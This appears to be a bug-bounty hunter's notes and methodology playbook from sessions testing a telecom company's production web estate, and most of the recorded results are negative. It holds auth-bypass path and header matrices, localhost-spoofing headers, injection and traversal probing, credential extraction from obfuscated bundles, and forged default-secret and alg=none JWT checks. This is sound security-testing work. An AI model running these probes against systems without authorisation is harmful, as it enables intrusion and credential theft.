Requested classes: IDOR, BAC, AUTH BYPASS, 2FA BYPASS, DOM XSS with browser execution, RCE,
CROSS-TENANT BOLA, BUSINESS LOGIC, SQLi, LFI.

**Outcome: no new P1.** The estate is hardened against every unauthenticated vector tested. This
part records the exact coverage so the next session does not repeat it, plus five new techniques
and one honest defect (an internal hostname leak).

## Coverage actually exercised

| Class | Surface | Method | Result |
|---|---|---|---|
| **AUTH BYPASS / BAC** | 248 protected operations over 4 API surfaces (dCPO 84, SD-WAN CAPI 58, `userapi.dih` 86, `digitalidcore.dih` 20) + PulseChat 36 | 22 path/method/header variants each | **0 bypasses** |
| **AUTH BYPASS** | Looking Glass internals (`/api/netcommand/`, `/api/snmp/`, `/api/flows/`, …) | 18 header vectors × 11 endpoints + 5 query tokens + 3 method overrides + 4 path normalizations | **all 403** |
| **SQLi / command injection** | Looking Glass `POST /api/lookingglass/` (`queryTerm`, `vantagePoints`) | character-by-character allow-list probe (46 chars × 2 query types) + 12 injection shapes × 3 media types | **no injection** — the validators are allow-lists |
| **RCE** | Looking Glass `netcommand` (runs commands on 14 edge routers) | auth-bypass matrix | **403, not reachable** |
| **DOM XSS (browser execution)** | 9 SPAs (cxdashboard, cockpit.dcpo, meeting-cockpit, vema, hesato, magentaquiz, portal.dih, main/smartwork.digipro, pulsechat) | JS taint map → app-level sink extraction → `autopoc.py` (harness validated: inert control correctly KILLed) | **no app-level source→sink chain** |
| **IDOR / BOLA** | `userapi.dih` (`/api/v1/{id}`, `/organization/{organizationId}`, `/group/{groupId}`, `/getContactperson/{organizationId}`, `/keycloak/findByEmail/{email}`) + `digitalidcore.dih` (internal wallet) | every declared-unauth operation probed without a token | **401 on every one** except public reference data (country list, ToS) |
| **BOLA / cross-tenant** | 453 DIH tenant deployments (`*.shared.dih.telekom.com`), incl. the Grafana stack (loki / tempo / vault) | per-tenant backend probing with each product's own API dialect | nginx **403** everywhere; `/metrics` reaches the app but is disabled |
| **LFI** | PulseChat `/assets|/public|/copilot/{filename}` | 9 traversal encodings × 3 routes | App-Gateway WAF 400 + app `File not found` — no escape |
| **SQLi (fleet)** | 453 tenant hosts × 20 config/API paths | signature comparison against each host's own catch-all | 1 hit only: a `.env` with **no credential** |

## Technique 34 — VERIFY THE API BASE BEFORE YOU SWEEP IT (my own bug, twice)

`sdwanapi.ipls.telekom.net` serves an **SPA at the root** and the API only under **`/capi`**
(the spec's `servers: [{"url": "/capi"}]`). My first sweep used the host root, so every request
hit the catch-all and the "protected" paths were never tested. The control that exposed it:

```
GET https://sdwanapi.ipls.telekom.net/zz-hunt-control-9f3a1c  -> 200, 3577 B  (the SPA)
GET https://sdwanapi.ipls.telekom.net/capi/v1/data/schema     -> 401, 83 B    (the API)
```

**Rule: before a sweep, probe a random path on the host AND on the API base. If the random path
answers 200 with the site's home page, you are on the SPA, not the API.** Same trap on
`sdwanportal` (the API is `/bff/capi` there) and it is why a whole sweep can be a no-op while
looking rigorous.

## Technique 35 — a 307 Location is data: internal hostnames leak in redirects

FastAPI's `redirect_slashes` answers a trailing-slash variant with **307** and a `Location` that
points at the **internal service**:

```
POST https://sdwanapi.ipls.telekom.net/capi/v1/data/transaction/<id>/apply/   (no credentials)
-> 307  location: http://dotr_capi:3010/capi/v1/data/transaction/<id>/apply
```

That leaks the container hostname (`dotr_capi`) and the internal port (`3010`) to an
**unauthenticated** caller. It also breaks naive clients — following the Location produces a DNS
failure, which is how it was found. Same response leaks `x-request-id` and a CSP that names
**`https://business-test-login.telekom.de`** — a *test* IdP in the production app's CSP.

Not a P1 (CWE-200, internal topology only). Recorded, and worth a low-severity note if a
"configuration hygiene" report is ever filed for this host.

## Technique 36 — character-by-character allow-list probing beats payload guessing

Instead of guessing injection payloads, ask the validator which characters it accepts. For the
Looking Glass:

* `queryTerm` (IP branch) accepts only `0-9 . / a-f A-F :` — everything else →
  "invalid characters or length".
* `queryTerm` (AS-path branch) accepts only `0-9`, **space** and `*` — letters are rejected with
  a *different* error (the union falls back to the IP branch), which is itself the proof that the
  two branches validate differently.
* `vantagePoints[]` elements are checked against the live inventory ("Not a valid vantage
  point") — so they never reach the device command.

**A validator that answers per-character is a validator that is working.** After this probe the
injection question is closed, not merely unanswered.

## Technique 37 — an OpenAPI `security: null` is a claim, not a fact

`userapi.dih.telekom.com` declares **30+ operations with no security**, including
`GET /api/v1/keycloak/findByEmail/{email}` (user lookup by email),
`GET /api/v1/group/{groupId}/existingUsers` (users in a group),
`GET /api/v1/getContactperson/{organizationId}`, `POST /api/v1/group/createGroup` and
`PATCH /api/v1/user/role/update`. Every one of them answers **401** without a token, and the
spec itself is served unauthenticated — so **the spec advertises an unauthenticated admin
surface that does not exist**. Always re-derive the real posture from the server.

## Technique 38 — `POST /api/filter/metadata/` and the "empty result" tell

`POST /api/filter/metadata/` is genuinely unauthenticated and returns `[]`. An empty array is
**not** a negative result — it means "the filter matched nothing". A filter endpoint that takes
user-supplied filter definitions is a SQL-building surface; the next session should try a real
filter body (a field/operator/value triple) rather than an empty one.

## Technique 39 — the DOM-XSS taint map must exclude framework code

The automated pass "file contains both a URL source and an HTML sink" matched **only** framework
internals (Vue runtime, React runtime, PrimeVue, jQuery, TipTap, DOMPurify, Countly) — because
those bundles contain every source and every sink. The app's own code was in the same file
(single-bundle builds), so the filter could not separate them.

What to do next time: **look for the render-code shapes** (`innerHTML:` as a Vue 3 render-fn
property, `__html:` as React's `dangerouslySetInnerHTML`, `v-html=` in a template) and print the
surrounding 300–400 characters so the *expression* can be read, rather than matching sink names.
A sink fed by a constant is not a sink; only a sink fed by a URL-derived value is a candidate.

The harness itself is validated: `autopoc.py` against `https://example.com/?xssprobe=AAAA`
returns `verdict: KILL, tier_reached: 2, kill_reason: "tier2: sink never ran"` — it does not
false-positive. Any future DOM-XSS claim must come from that harness's JSON, not from a grep.

## Technique 40 — `HEAD` on a catch-all answers 200 with an empty body

A `HEAD` request returns **200** with `Content-Length` of the SPA but an **empty body** — so a
"status differs from baseline" detector flags every HEAD as a hit. Always compare the **body**, not
the status, and treat HEAD separately (it can never carry data).

## Open thread left for the next session

* `POST /api/filter/metadata/` (Looking Glass) — unauthenticated; try a real filter body.
* `business-test-login.telekom.de` — a **test** IdP referenced by the production SD-WAN CSP;
  check whether it is reachable and what it hosts (it is in scope via `*.telekom.de`).
* The two-step username-verdict thread on the customer IdP (`accounts.login.idm.telekom.com`) is
  still unproven — it needs a *known* customer address, which has not been found.
* `*.shared.dih.telekom.com` tenants: 10 of them run a real backend behind nginx 403; the
  allowlist that lets `/metrics` through is worth mapping (one request per path).

---

# APPENDIX 4 — the "requested class" sweep: how to prove a class is closed

## 0. The rule

A class is closed when you can say **"N operations × M variants, zero hits"**. It is *not* closed
when you say "I tried a few payloads". Every row below is written that way so the next session
knows what NOT to redo.

## 1. AUTH BYPASS / BAC — the 22-variant matrix

For every protected operation, try the variants **and compare the BODY, not the status**:

```
trailing-slash   /p/            dot          /p/.          dotdot       /p/..
semicolon        /p;            semicolon-mid /;p           double-leading //p
double-inner     /a//b          upper        /P            pct-slash    /p%2f
pct-slash-inner  /a/%2fb        trailing-%20 /p%20         trailing-%00 /p%00
query            /p?a=1         orig-url     X-Original-URL: /p
rewrite-url      X-Rewrite-URL: /p          fwd-host      X-Forwarded-Host: localhost
fwd-prefix       X-Forwarded-Prefix: /public OPTIONS        TRACE
method-override  X-HTTP-Method-Override: GET   method-query  ?_method=GET
```

**What each verdict means:**

| verdict | reading |
|---|---|
| `401`/`403` | still protected |
| `405` | **no such route** — the auth dependency never ran; not a bypass |
| `404` | no such route |
| `400` | the edge (nginx / WAF) rejected the shape |
| `307` | redirect_slashes; **follow it against the same host** and look at the `Location` |
| `200` + the site's own home page | the catch-all, not data |
| `200` + anything else | **a real hit — investigate** |

`HEAD` always answers `200` with an empty body on a catch-all; treat it separately, it can never
carry data.

## 2. VERIFY THE API BASE FIRST (the mistake that makes a whole sweep a no-op)

```bash
curl -s -o /dev/null -w "%{http_code} %{size_download}\n" "https://HOST/zz-hunt-control-<rand>"
curl -s -o /dev/null -w "%{http_code} %{size_download}\n" "https://HOST/<api-base>/zz-hunt-control-<rand>"
```

If the **random** path answers 200 with the site's home page, you are on the SPA, not the API.
The API base comes from the spec's `servers` (`/capi`, `/bff/capi`, `/api/v3/lila`) or from the
SPA's runtime config. A sweep against the wrong base looks rigorous and tests nothing.

## 3. INJECTION — probe the validator character by character

Instead of guessing payloads, **ask the validator which characters it accepts**: append one
character at a time and read the message. If the app says "invalid characters or length" for
everything except `[0-9a-fA-F.:/]`, the injection question is **closed**, not unanswered.

Watch for the **different error per branch** — a union of two request models reports the failing
branch's message, so `letters rejected` vs `quote rejected` tells you the two validators differ.

## 4. AUTH-BYPASS MATRIX for a 403 API (FastAPI/Django/Express)

```
X-Forwarded-For: 127.0.0.1      X-Real-IP: 127.0.0.1     X-Originating-IP: 127.0.0.1
X-Remote-IP / X-Client-IP         X-Forwarded-Host: localhost
Referer: https://<the site>/      Origin: https://<the site>
Authorization: Bearer <empty|garbage>   Authorization: Basic <b64>
Cookie: session= / token= / auth=       X-API-Key / Api-Key
?token= / ?api_key= / ?access_token=    X-HTTP-Method-Override: GET
```

Also check the **scheme** variants of the body (`application/json` vs `x-www-form-urlencoded` vs
`multipart`): if the OpenAPI declares three media types but the server only accepts one, the
others are a different code path — sometimes with a different validator.

## 5. An OpenAPI `security: null` is a claim, not a fact

Specs lie: an operation declared with no security may still answer `401`. Enumerate the
"declared unauthenticated" operations, probe every one **without a token**, and treat the spec as
a **list of candidates**, never as the finding. The interesting part is often the **difference**
between the two.

## 6. DOM XSS — exclude framework code before believing a taint map

A bundle contains every source and every sink (Vue runtime, React runtime, PrimeVue, jQuery,
TipTap, DOMPurify). "This file contains `location.hash` and `innerHTML`" therefore matches
everything. Match the **render-code shapes** instead and print the expression:

| framework | compiled shape to look for |
|---|---|
| Vue 3 | `innerHTML: expr` as a **render-function property** |
| React | `__html: expr` |
| Vue template | `v-html="expr"` |
| imperative | `el.innerHTML = expr`, `insertAdjacentHTML(...)`, `document.write(...)` |

A sink fed by a constant is not a sink. The chain must be
`URL param → app code → sink → reaches DOM → sanitiser?` and the proof is the harness's JSON
(`verdict=PASS, tier_reached=4, executed_origin == target_origin`), never a grep.

## 7. Record what a class's absence was worth

A closed class is a result. Write it as **"N operations × M variants, zero hits, on these
surfaces"** — with the exact surfaces — so the next session spends its budget on what is still
open. "I tried some payloads" is worth nothing.

### L-CONFIGMAP - the per-tenant runtime config is the whole estate

Multi-tenant platforms hand every tenant a subdomain and a generated client
configuration that is served to anonymous visitors. It is the cheapest recon in
the entire class and it is almost always a directory listing with extra steps.

Look for: `/config.js`, `/configuration/config.js`, `/env-config.js`,
`/api/config`, `window.__RUNTIME_CONFIG__`, `window.config`, `window._env_`.

Read **every** key, then quantify. One engagement yielded, from 136 tenant
hosts: 105 distinct customer legal names, 125 distinct government-issued
business identifiers, 134 distinct per-tenant OIDC client ids, the identity
provider per tenant, and the per-tenant API base paths. That is a CWE-200
finding with a real blast radius, and it was found with ~150 GET requests.

Two production defects travel in the same file and are worth quoting: an
unrendered template literal (`${orgName}`) and a placeholder (`CHANGEME_APP_ID`).
Both prove nobody validates the generated config before it is served.

Always sweep the same file for secrets and report the count, so the report is
not mistaken for a secret leak when it is not one - and always check whether
the same data is published elsewhere on purpose before writing.

### L-IDPPROXY - the third-party IdP becomes in scope through a proxy

A platform that proxies its IdP same-origin (so the browser needs no CORS)
rewrites the OIDC discovery endpoints onto **its own** hostname. The IdP's apex
may be a third-party domain and out of scope; the proxy is the customer's
host, so the realm's token endpoint is in scope.

From one tenant host the whole realm was reachable at
`/api/swagger-ui/idp/0/protocol/openid-connect/{token,userinfo,certs,
introspect,revoke}` plus the account console, and the realm turned out to have
Direct Access Grants enabled for two public clients with no rate limiting.

* Fetch the discovery document **through the proxy**; read the rewritten
  endpoints.
* Run the per-client grant matrix through the proxy and use the Keycloak
  discriminator (`invalid_grant` = the grant ran, `unauthorized_client` = the
  policy is off, `invalid_client` = no such client). Three answers on one
  endpoint is the proof.
* Test the remaining grant types and record their answers.
* Test dynamic client registration: a `Max Clients Limit` rejection proves the
  service is live and only a quota stands in the way.
* Do not register anything; the rejections are the evidence.

### L-CATCHALL - a 200 is not an endpoint, and the base matters

SPA hosts answer `200` with one identical HTML shell for every path. Test the
API at its **documented base** (`/capi`, `/api`, `/v2`); at the root you will
be reading the shell and calling it a 200. Always compare against a random
control path, and treat only a JSON body as data.

### L-DOWNGRADE - cookie attribute and plaintext redirect are one chain

A session cookie without `Secure` matters only if a plaintext request follows
it. Test the chain: the TLS response sets the cookie without `Secure`; the
app's own redirect chain then issues a plaintext request; the id is **not
rotated** on that hop; the captured id is **accepted** when replayed over TLS.

Sweep the estate for it - one request per host, flag any `Location: http://` -
because the finding is the class, and list the out-of-scope hits so the scope
exclusions are auditable.
## 2026-11-17 — counting and filing a report corpus without losing reports

When a hunt produces many reports across several batch folders, the *count* is itself a
claim and it is wrong more often than it looks. Five traps, all silent:

* **The report number is not a key.** Fourteen numbers were used by two *different* reports
  each (two files start with `100`, two with `241`, …); keying by the leading number
  silently merged 14 pairs and lost 14 reports — the total was 7 % short and the shortfall
  was invisible. **Key on the file name**; the only legitimate duplicates are the same file
  name in two batch folders. Give a shared number a letter (`241a`, `241b`) in the index.
* **Numbers are not fixed-width.** `13-`, `75-`, `99-` sat next to `241-`, `262-`; a
  three-digit match left 24 reports unnumbered. Match the width the corpus uses.
* **A table's HEADER row parses as data.** A batch index whose header read
  `| … | Severity | Confidence |` produced a severity bucket literally called
  "Confidence". Check whether the matched line is the header row, and exclude index files
  by their *title* — `INDEX.md` was excluded, `247-…-INDEX.md` was not.
* **Another report's CVSS in a cross-reference is not your score.** "reported as Report 182
  (CVSS 9.1)" scored report 184 as Critical. Strip cross-references before reading a score;
  prefer the score in the report's own assignment (`= **5.3** (Medium)`).
* **A finding on an out-of-scope host does not set the severity.** Three `(Severity:
  Critical)` labels on `*.tsi-dev.*` (out of scope) in a report whose in-scope part was
  Medium: the report's severity is the highest severity among its **in-scope** findings.

And the first severity word must be the **leftmost in the text**, not the first in your
enum — "Medium — same as the Critical-rated report 216" is Medium, not Critical.

**Verify the folder from the disk, not from the builder's memory**: every report filed
exactly once, nothing lost between source and folder, every `evidence/…` path a report
names resolves in its new home, and the index matches the folders. A severity is a claim;
it must be traceable to a line in the document.
---

## 2026-11-19 — reading an artefact estate and a self-service sign-up flow

### L-BUILD-CERTS — valid-today certificates in an image are usually build artefacts

Fifty-two credential files came out of three images: 14 usable private keys, 27
certificates, 18 pairs. None was live. The three measurements that proved it — all local,
no target contact: the **mint window** (a nine-second span for the whole PKI), the
**subject** (`CN=foo`, `CN=bar`, `CN=baz`), and the **generator** (the image's own
`generate-certs.sh`, with `PASSWORD="$RANDOM$RANDOM$RANDOM"`). Rule: a published private
key is a finding; a published private key for a certificate that expired two years ago is
still a finding, but it must be **stated as expired**, and a currently-valid one must be
checked against the build script before it is called live.

### L-VENDOR-SAMPLE — `O=Internet Widgits Pty Ltd` is openSSL's own default subject

Three "Luna HSM client keys" were the HSM vendor container's sample material
(`O=Internet Widgits Pty Ltd`, `O=Chrysalis-ITS`, `CN=Sardal`). A certificate whose subject
is an openSSL default or a vendor name is a **sample**, not a deployment secret. Check the
certificate's O/CN before ranking a key material finding.

### L-IGNORED-PARAM — test an id parameter with a value that cannot exist

`?enc_id=X` returned the caller's own record for every X. The parameter was ignored. An
ignored parameter looks identical to a **broken access control** until you send an id that
cannot exist: if the answer does not change, the record is chosen by the session and the
only test that means anything is **two accounts**.

### L-TEAM-BUNDLE — the low-privilege bundle often contains the high-privilege API

The careers bundle shipped `succession_plans`, `talent_card/bulk_download`, `hrbp_team`,
`wfr/*`, `approval/*`, `quicksight/*`. Each answered `403 Permission denied` to a candidate
session while its own endpoints answered 200 — a working role gate. **Enumerate the whole
surface and test it as the lowest role you can obtain; report the gate working as a
negative result.**

### L-ORACLE-THROTTLE — record the throttle with the oracle

The sign-up `account_info` endpoint answers `200 "User found"` vs `404 "No user found"` for
any address with no session. It allowed 4 probes, then 429 for ~30 s. Measure the budget
and put the number in the report — the oracle's value is bounded by it.

### L-SPA-FALLBACK — the same 200 bytes for every path is a fallback, not a route

`/api/*`, `/backend/*` and a control path all answered the identical 1172-byte HTML shell.
That is nginx's SPA fallback. The real API sat at `/backend/api` (found by reading `baseUrl`
in the compiled client). Always include a path that cannot exist and compare **byte size and
content type**, not just the status.

### L-SELFSERVICE-OTP — automating a sign-up is a five-step state machine, and the mailbox is the clock

consent screen → e-mail → "use a one-time code" (this mails a fresh code) → poll the inbox →
submit. The account is **pending until the code is entered**; before that, the login page
correctly says "We don't recognize this email". `Create Password` and `Use a one-time code`
are alternatives, and only the second one can be completed from a temp-mail inbox. Two
independent accounts are what turn any object test into a real cross-account test.
---

## 2026-11-19 (second pass) — the controls that make a "finding" disappear

* **Measure an OTP budget at the API, not in the page.** "2 attempt(s) remaining" was a UI
  string; the API enforced it (`400`→`400`→`429 "Maximum verification attempts exceeded"`)
  and separately throttled resends (`429 "Please wait 29 secs"`). Three guesses per 30 s
  against a six-digit code is not a brute-force primitive.
* **Test an OTP sender against an address that never registered.** It answered
  `400 "Contact consent is required to proceed"` — no arbitrary-address mail flooding.
* **A redirect is only open if the HOST changes.** A `Location` that keeps the brand domain
  and merely carries the attacker string in the path is a same-origin redirect. Compare
  `urlparse(location).netloc`, never `'evil' in location`.
* **Identical empty `500`s for every payload are a dead script, not an oracle.** With no
  differential there is no claim.
* **A draft object is the safe object for a cross-account test** — same shape, no human
  downstream.
* **Zero corpus coverage is a hunting map.** Counting the report tree per class showed
  request smuggling at 0, XXE at 2 and deserialization at 1 — those gaps are where a fresh
  class can still be found on a heavily swept estate.
---

## 2026-11-19 — how to find the part of an estate nobody has looked at

**Subtract the report tree from the corpus.** Live in-scope hosts (4,888) minus every host
named in any finding (564) = **1,511 hosts in no report**, on an estate with 200+ existing
findings. That subtraction, scope-filtered for dev/test/uat labels, is the cheapest new
surface available and it produced the session's best two findings.

**Title-first fingerprinting beats path scanning.** One `GET /` per host, then group by
`<title>` + `Server`:

```
other 1070 · default 56 · servicenow 10 · sonarqube 2 · argocd 1 · coder 1
```

That is how an exposed **Coder** (a workspace provisioner) and an exposed **Argo CD** (a
GitOps deployer holding cluster credentials) were found — by product name, not by a
wordlist hit. Products to look for by title: Coder, Argo CD, Backstage, Keycloak, Jenkins,
GitLab, Grafana, Harbor, MinIO, SonarQube, privacyIDEA, ntfy, Yopass, Qualys, ServiceNow.

**A version plus a vendor advisory is a finding; a version plus a *checked precondition* is a
better one.** Argo CD v3.1.1 sat inside three Critical advisory ranges — but its anonymous
`/api/v1/settings` showed `kustomizeOptions.BuildOptions` empty, so the `--enable-helm`
advisory did not apply. Read the product's public config before counting a CVE, and say
which precondition is met and which is not.

**Test an open-by-config service on a thing you create.** ntfy advertised
`require_login:false`, but a publish to a freshly generated random topic returned
`403 forbidden` — the publisher ACL was doing its job. Never probe an internal-looking topic
name to find that out.

**Uniform "not found" can mean an empty backend.** privacyIDEA answered
`ERR904 "The user can not be found in any resolver"` for every name including `admin` — a
resolver that is not reachable anonymously, not an enumeration defence. Check whether
anything is behind the endpoint before calling the uniformity a control.
---

## 2026-11-19 — after the sweep: what 1,454 untouched hosts actually contained

A 28-agent parallel sweep of every untouched in-scope host (1,506 probes, 1,176 alive)
identified ~40 products — Coder, Argo CD, OpenBao, Open WebUI, Keycloak, Langfuse, Grafana,
Nextcloud, Kong, Cumulocity, Relution, Roundcube, Payload, Eclipse Datacenter Connector,
Digital Twin Registry, QualysGuard, Pushgateway, LiveKit, Looker, MCP servers — and produced
**no reportable exploitable condition**. Every one terminated in OIDC, SSO, a 401, a 403 or a
CAPTCHA.

The two lessons worth keeping:

**A version banner is not a finding.** Both platforms exposed their version unauthenticated
*by design* (upstream registers the build endpoint on the public router). A report that scores
a banner High is closed first. Record the version, the advisory id, the affected range and the
**unmet precondition** — as Informational.

**A 401 is a gate only if a non-existent path in the same router does not also 401.** The
verifier showed `/api/v1/applications/zzz-does-not-exist` returning the identical
`401 "no session information"` — so eight 401s evidenced nothing. Pair every auth-surface
claim with that control.

**What the sweep is for:** the inventory. Knowing that `openbao.tcloudlz` runs an unsealed
OpenBao 2.6.1, that `ai.tcloudlz` is Open WebUI with signup closed, and that
`keycloak.tcloudlz` has ROPC enabled but a Trusted-Hosts policy on client registration is what
lets the next session skip straight to the one endpoint that might misbehave.
---

## 2026-11-21 — the Cloud of Things app family, and how to read an obfuscated bundle

### L-APPFAMILY — one host, several apps, one API

When a host serves `/apps/<contextPath>/`, each app is a SEPARATE product with its own
API, its own auth and its own published configuration:

* each app publishes a `cumulocity.json`-style descriptor (`key`, `type`, `availability`,
  `resourcesUrl`, `contextPath`) -- read them all, they name the estate;
* an app's descriptor often points at a sibling that is **not deployed on that host**
  (a stub that redirects to `/apps/<other>/index.html` that 404s) -- chase it elsewhere;
* one shared runtime-options file may be served for ANY app name
  (`/apps/public/public-options@app-<anything>/options.json`) -- one file, not per-tenant;
* an app's own microservice is proxied under `/service/<name>/api/...` and is gated by the
  tenant, so **"the API 401s" does not mean the microservice is safe** -- authenticate
  first, then read.

### L-OBFUSCATOR-ARRAY — decoding a javascript-obfuscator string array without any tool

The standard obfuscator hides every string in a rotated, encoded array. It is not
protection. The decoder is reproducible in ~40 lines of Python:

1. `var a1_0x3ae9 = [ ... ]` -- the array; the rotation IIFE is
   `_0x176d19(++0x1bd)` and the effective number of left-shifts is **445**
   (the loop runs while `--n` is truthy, so it is `n-1` shifts);
2. each entry is decoded with **base64 over a CUSTOM alphabet**
   (`a-z A-Z 0-9 +/ =`, i.e. lowercase first -- translate it to the standard alphabet
   before decoding);
3. the bytes are then **percent-decoded** (bytes -> utf-8) and finally **RC4**-ed with
   the key given at the call site;
4. call sites look like `a1_0x176d('0xd74','VxjM')` -- the index is a hex STRING.

Do this in the harness, so the report can say "the credential is inside the public file"
and prove it. A report that shows only the decoded value is a claim; a report that shows
the decoder and the call site is evidence.

### L-SERVICE-ACCOUNT-PATTERN — where the class hides

Telekom-family apps ship a **service account** for their own backend calls: a username,
a password, and the API base. Symptoms:

* the password is used in TWO places -- an `Authorization: Basic` header and an OAuth
  password grant fallback;
* the identity has an `*_OWN_ADMIN` role -- user management scoped to its own objects;
* the grant's response body is EMPTY and the token arrives in `Set-Cookie:
  authorization=<jwt>` -- so a harness that parses the body finds "no token" and wrongly
  concludes the grant failed. **Print the headers.**

### L-VALIDATE-OR-DROP — a candidate credential is not a finding

Sweep first, then validate each candidate against the live API with a paired control.
In one sweep of 1,140 hosts, 1,104 raw candidates reduced to **zero live credentials**:
translation strings, vendor placeholders (`myLogin:myPassword`), doc-comment examples, and
empty arrays. Two apps that shipped an obviously-odd credential (`beed:boop`) answered
identically with and without it -- closed by the control, not by reading the file.

---

## L-SIGNATURE-SWEEP — the product's own signature finds whole product classes

Beyond the 81k-host name harvest, sweep **every live in-scope host** for the endpoints the
PRODUCT answers on any instance. A product that is deployed per-tenant leaves a signature
path on every one of its tenants, and the sweep finds them all at once:

| product | signature path | what the sweep returns |
|---|---|---|
| Cumulocity / CoT | `/tenant/loginOptions`, `/apps/<app>/cumulocity.json`, `/apps/<app>/js/app.<hash>.js` | every tenant, every app, every shipped bundle |
| Keycloak | `/realms/master/.well-known/openid-configuration` | every realm instance in the estate |
| Spring Boot | `/actuator` | every actuator-exposed app |
| Wiki.js | `/graphql` | every knowledge base |
| Jersey / WADL | `OPTIONS /<api-prefix>/<any-route>` | every API whose description is published |

Rules that make the sweep trustworthy:

* **One control per path, and compare BODIES** — strip the path from both bodies first;
  a length comparison is defeated by any echo page (see L-BODY-CONTROL).
* **Filter to in-scope and exclude the label hosts** (`-dev`, `-test`, `.uat.`, …) before
  spending requests.
* A host that answers the signature is only a *candidate*; the product's data API must
  then be probed separately with a credential control.
* The sweep's real payoff is usually not the host you started from: it is the **second
  tenant, the second environment, or the second namespace** that the same shipped secret
  reaches.

## L-WILDCARD-NAMESPACE — do not assume the host must be discovered

If a namespace resolves for a name that never existed, then "the attacker needs the right
hostname" is not a mitigation. Test it in one request: resolve and fetch a made-up name
(`zzctrl-this-name-does-not-exist-9x.<namespace>`) and compare the body with the known
host's. Check the certificate's SAN list too — a wildcard certificate without a wildcard
DNS record still publishes every name. Two namespaces can be wildcards for one product,
and a shipped credential in a bundle is then published under any name in both.

---

## L-ACTUATOR-INDEX — read the actuator's index before assuming /env or /heapdump

`GET /actuator` answering 200 is the *start* of the check, not the finding. Spring Boot
publishes only the endpoints that are enabled, and the index's `_links` map says which:

```json
{"_links":{"self":{...},"health-path":{...},"health":{...}}}
```

* **Only `self` + `health` in `_links` = the actuator is health-only.** There is no
  `/actuator/env`, no `/actuator/heapdump`, no `/actuator/mappings` — that is not a finding,
  and `/health` is on the never-report list anyway.
* `env`, `heapdump`, `configprops`, `beans`, `mappings`, `loggers`, `threaddump` in `_links`
  = a real exposure; `/actuator/env` carries credentials and `/actuator/heapdump` carries
  every secret in the process — both are P1 when unauthenticated.
* Always pair with a control path (`/actuator/env-zzctrl`) and compare bodies, because a
  catch-all answers 200 for everything.

## L-OPENAPI-ROUTES — the document is a map; walk it and then read it

A published OpenAPI/Swagger document is two findings at once, and they need different work:

1. **the routes it names** — ask every route without a credential. The document's
   `securitySchemes` is what the *author* declared, not what the server enforces: a route
   outside the scheme, or on a host the scheme was never applied to, may answer 200. A
   route with a path parameter needs a control id that cannot exist.
2. **the document itself** — it is public, so read it for what it leaks: an internal
   hostname (NXDOMAIN from the internet), an RFC-6598 address (`100.64.0.0/10`, not
   routable and unfindable by scanning), a cleartext-HTTP OAuth2 issuer, or the full
   management route map. That is an information-disclosure finding in its own right, and it
   is usually the stronger half.

Report both halves, and say plainly that the data API answered 401 — the severity then
matches what was actually demonstrated.

---

## L-MOUNT-PREFIX — census the product, not the hostname

A signature sweep over hostnames finds the product at the root and misses every instance
that is **mounted under a path**. Sweep the signature under the plausible mount points as
well — it costs one extra request per host per prefix and it is the difference between a
census that is complete and one that is a sample.

| product | root signature | the mounts to try as well |
|---|---|---|
| Keycloak | `/realms/master/.well-known/openid-configuration` | `/auth`, `/keycloak`, `/sso`, `/idp`, `/iam`, `/kc`, `/realms`, `/oauth`, `/login`, `/identity` |
| Spring Boot | `/actuator` | `/api/actuator`, `/mgmt/actuator`, `/admin/actuator` |
| ArgoCD | `/api/v1/settings` | `/argo-cd/api/v1/settings` |
| Grafana | `/api/health` | `/grafana/api/health` |
| GitLab | `/api/v4/version` | `/gitlab/api/v4/version` |

Always pair each probe with the control **at the same prefix** — a control realm under
`/auth` proves the `/auth` mount really exists.

**Two more census lessons from the same hunt:**

* **Key the census on a response HEADER, not a body string** when the product sets one
  (`x-goog-iap-generated-response: true` for Google Cloud IAP). Headers are status-independent.
* **Re-run the census when a report ages.** A finding can move host *and* mount point; the
  re-run found both a moved hostname (the OTC status dashboard) and a missed mount
  (`/auth`, `/keycloak`).

<!-- 2026-11-22 lessons (appended by a Keycloak-census + AI-platform session) -->

---

## L-SPA-CONFIG-CAPTURE — read the app's OWN traffic to get its server-injected config

The highest-yield unauth reconnaissance step of this session was not a sweep. It was
**driving the app's own login form in a real headless browser and reading the request it
sent.**

A modern SPA (Next.js + `@supabase/ssr`) does **not** carry its backend URL or key as a
bundle literal — they are injected server-side and handed to the browser at runtime, so
grepping the bundle finds nothing and proves nothing. The browser has them.

```python
page.on('request', lambda r: print(r.url, r.headers.get('apikey')))
page.goto('https://target/app/auth/sign-in', wait_until='networkidle')
page.fill('input[name="email"]', 'zzq9k7v3-nonexistent-probe-9f2b@invalid.example')
page.fill('input[name="password"]', 'zz-not-a-real-password')
page.click('button:has-text("Sign in")')
```

**One failed attempt is enough.** The identity cannot exist, so no account is created and
one failure cannot lock anything out — and the request the app makes carries the backend
URL, the public key and the exact API shape. That single capture turned "a marketing site"
into "a Supabase instance with a known anon key", and from there into two findings.

This is the cheapest recon in the whole playbook. **Do it before any sweep on any SPA
host.** (Companion: `xss-hunter`'s `autopoc.py` drives a real browser anyway — the same
session can capture the config.)

## L-SUPA-ANON — the Supabase anon-posture checklist

The anon key is public by design, so its publication is never the finding. The **posture
behind it** is. Run all of it, unauthenticated, with the anon key:

| probe | what a good answer looks like |
|---|---|
| `GET /rest/v1/` | the OpenAPI schema root — **often served even when every table is denied**. A readable schema is a real disclosure. |
| `GET /rest/v1/<table>` for each named view | `401 42501` = denied. Good. |
| `GET /rest/v1/<a name that cannot exist>` | `404 PGRST205`. **The difference between the two answers is a table-existence oracle.** |
| `GET /auth/v1/settings` | the signup policy, the enabled identity providers, autoconfirm, SAML/passkeys. Usually readable by anon — a config disclosure. |
| `GET /auth/v1/health` | the exact GoTrue version — pins the component for a CVE search. |
| `GET /storage/v1/bucket` | a non-empty list is a data leak. |
| `GET /auth/v1/admin/users` | must be `403`. |
| a forged `role=service_role` token with the well-known **default** JWT secrets, and `alg=none` | must be refused (`PGRST301`). A refusal is a clean negative worth recording. |
| the sign-in endpoint, with a registered and a never-registered address | identical answers = no account-existence oracle. |

**The base tables behind the views** (the ones the schema root does not list) are still
enumerable through the two-error split, so sweep a name list built from the app's own
vocabulary.

**If sign-up is enabled** (`disable_signup: false`) but the mailer refuses external
domains, the instance accepts registrations that nobody can complete — say so, and leave
the authenticated surface explicitly untested rather than implying it was checked.

## L-DYNAMIC-REG — the dynamic client registration checklist

An open OAuth **dynamic registration** endpoint is only a finding in combination with what
it lets you do. Test all of it:

1. `POST <registration_endpoint>` with a normal `https://` redirect URI — does it issue a
   `client_id`? (201 Created = open.)
